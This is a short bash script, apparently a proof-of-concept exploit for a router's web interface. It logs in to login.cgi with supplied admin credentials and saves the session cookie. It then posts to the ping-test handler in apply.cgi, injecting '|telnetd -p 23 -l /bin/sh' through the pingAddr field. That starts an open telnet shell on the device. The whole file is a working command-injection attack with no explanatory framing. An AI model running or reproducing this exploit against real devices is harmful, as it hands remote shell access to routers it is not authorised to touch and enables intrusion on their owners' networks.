#!/bin/bash

if [ -z "$IP" ]; then
    echo "Error: IP is unset or empty." >&2
    exit 1
fi

if [ -z "$ADMIN_USER" ]; then
    echo "Error: ADMIN_USER is unset or empty." >&2
    exit 1
fi

if [ -z "$ADMIN_PASS" ]; then
    echo "Error: ADMIN_PASS is unset or empty." >&2
    exit 1
fi


# 1. get the "kz_userid" cookie through login
echo '[*] Logging in...' >&2
curl -v "http://$IP/login.cgi" \
  -X POST \
  -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:162.0) Gecko/20100101 Firefox/162.0' \
  -H 'Accept: */*' \
  -H 'Accept-Language: en-US,en;q=0.9' \
  -H 'Accept-Encoding: gzip, deflate' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Origin: http://$IP" \
  -H 'Sec-GPC: 1' \
  -H 'Connection: keep-alive' \
  -H "Referer: http://$IP/login.asp" \
  -H 'Priority: u=0' \
  --cookie-jar session.txt \
  --data-raw 'submit_button=login&submit_type=do_login&change_action=gozila_cgi&password=&username='$ADMIN_USER'&passwd='$ADMIN_PASS

echo '[*] Proceeding with injection...' >&2
# 2. send the actual telnetd kickstarter
curl -v "http://$IP/apply.cgi" \
  -X POST \
  -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:162.0) Gecko/20100101 Firefox/162.0' \
  -H 'Accept: */*' \
  -H 'Accept-Language: en-US,en;q=0.9' \
  -H 'Accept-Encoding: gzip, deflate' \
  -H "Referer: http://$IP/private/GP/ping.asp" \
  -H "Origin: http://$IP" \
  -H 'Sec-GPC: 1' \
  -H 'Connection: keep-alive' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Priority: u=0' \
  -H 'Pragma: no-cache' \
  -H 'Cache-Control: no-cache' \
  --cookie session.txt \
  --data-raw 'submit_button=ping_test&submit_type=do_ping&change_action=gozila_cgi&pingAddr=|telnetd -p 23 -l /bin/sh&web_net_mode=ipv4&id_pingPacketSize=56&id_pingTimeout=10&id_pingCount=4'
